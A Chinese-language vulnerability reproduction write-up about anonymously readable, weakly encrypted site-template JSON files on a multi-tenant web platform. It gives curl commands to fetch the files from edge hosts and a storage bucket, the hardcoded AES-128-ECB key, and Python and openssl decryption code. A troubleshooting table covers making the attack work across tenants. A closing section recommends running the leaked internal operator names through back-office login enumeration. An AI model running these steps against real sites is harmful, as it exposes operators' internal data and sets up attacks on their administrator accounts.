# /fapage/sd/<host>.json 站点模板配置匿名读取

## 1. 漏洞形态
平台把每个租户站点的“站点模板配置”以静态 JSON 形式挂在边缘层：

    https://<lobby-host>/fapage/sd/<host>.json

响应 200 + `application/json`，body 是一整段 Base64 密文（约 1.3KB，首字符不是 `{`）。
同一份对象在资源桶里也有一份同路径副本：

    https://<bucket>-<siteCode>-ppp.oss-ap-southeast-1.aliyuncs.com/fapage/sd/<host>.json

两处都不带任何鉴权，匿名可读。

## 2. 加密
前端把 passphrase 直接当 WordArray 传给 CryptoJS，于是 `"thanks,pig4cloud"` 的 16 个 UTF-8 字节
正好就是 AES-128 的 key，模式 ECB，padding Pkcs7。key 硬编码在 `https://vip.<domain>/js/index-*.js`
的 `De()` 函数里（同栈 /cocos/config_data.json 用的是同一把 key）。

## 3. 复现

### 3.1 取密文

```bash
# a) 直连真实主机
curl -s --noproxy '*' -k https://vip.<domain>/fapage/sd/vip.<domain>.json -o f.bin

# b) 固定边缘 IP + 任意 *.domain 的 SNI/Host（证书为通配证书）
curl -s --noproxy '*' -k --resolve zz.<domain>:443:<edge-ip> \
  https://zz.<domain>/fapage/sd/vip.<domain>.json -o f.bin

# c) 资源桶镜像（siteCode 已知，或先从 /cocos/config_data.json 解出）
curl -s --noproxy '*' -k \
  https://<bucket>-<siteCode>-ppp.oss-ap-southeast-1.aliyuncs.com/fapage/sd/vip.<domain>.json -o f.bin

wc -c f.bin        # ≈1344
head -c 32 f.bin   # 形如 Rwo0xwwB3bfQSQwQ/UqI...（不是 "{"）
```

### 3.2 离线解密

```python
import base64, json
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

raw = base64.b64decode(open("f.bin", "rb").read().strip())
d   = Cipher(algorithms.AES(b"thanks,pig4cloud"), modes.ECB()).decryptor()
pt  = d.update(raw) + d.finalize()
pt  = pt[:-pt[-1]]           # 去 Pkcs7，不要写死 -2
print(json.dumps(json.loads(pt), ensure_ascii=False, indent=2))
```

```bash
# 等价 openssl 写法
openssl enc -d -aes-128-ecb -K $(printf 'thanks,pig4cloud' | xxd -p) -in <(base64 -d f.bin)
```

### 3.3 明文结构（字段清单，值按租户不同）

```json
{
  "operator": "wns1688",
  "operatorName": "wns1688",
  "siteCode": "2636",
  "templateCode": 190566,
  "templateName": "代理占成测试",
  "id": 3458764513820571495,
  "channelIdList": [316745363],
  "externalLink": ["https://<domain>/?id=316745363"],
  "customerServiceLink": "https://<cs-host>/chat/index?channelId=...",
  "auditStatus": 2,
  "operationTime": "..."
}
```

- `operator` / `operatorName`：**内部运营账号名**，直接可作为后台登录名候选；
- `siteCode` / `templateCode` / `templateName`：租户号与模板号，用于判定账号归属与模板形态；
- `id`：内部雪花 id（19 位），可用于枚举/关联其他接口；
- `channelIdList` / `externalLink` / `customerServiceLink`：推广渠道与客服外链，暴露运营拓扑；
- `auditStatus` / `operationTime`：配置审计状态与操作时间，属后台字段，前台不需要。

## 4. 判据
200 + 纯 Base64（首字符非 `{`）+ 解密后 JSON 含 `operator` / `siteCode` / `templateCode`
任一组合。

阴性对照：

```bash
curl -s -o /dev/null -w '%{http_code}\n' --noproxy '*' -k \
  https://vip.<domain>/fapage/sd/zzz-nonexistent.json     # 期望 404
```

## 5. 失败原因排查
| 现象 | 原因 / 处理 |
|---|---|
| 返回 HTML / 4xx | 文件名必须与站点 host 完全一致；换 `vip.` `www.` `h5.` `9.` `agent.` 前缀逐个试 |
| 解密出乱码 | 个别运营方前端改成 `sk.getSK()/getRK()` 变体（CBC + IV），先 ECB，失败就在 bundle 里读 `De()` 取准确算法 |
| 200 但 body 极短 | CDN 软 404 / 错误页，用上面的阴性对照排除 |
| 换出口后内容变化 | 不同边缘节点缓存的租户模板不同，固定 `--noproxy '*'` 或固定 `--resolve` |
| 桶路径 403 | bucket 名与 siteCode 不匹配，先解 `/cocos/config_data.json` 拿真实 siteCode |

## 6. 后续用法
解出的 `operator` 拿去跑后台登录名枚举（同栈 `/hall/api` 有账号存在性 oracle）；
`siteCode + templateCode` 用于区分租户与模板；`channelIdList` 指向推广渠道。
本漏洞本身只到信息泄露，不给登录态。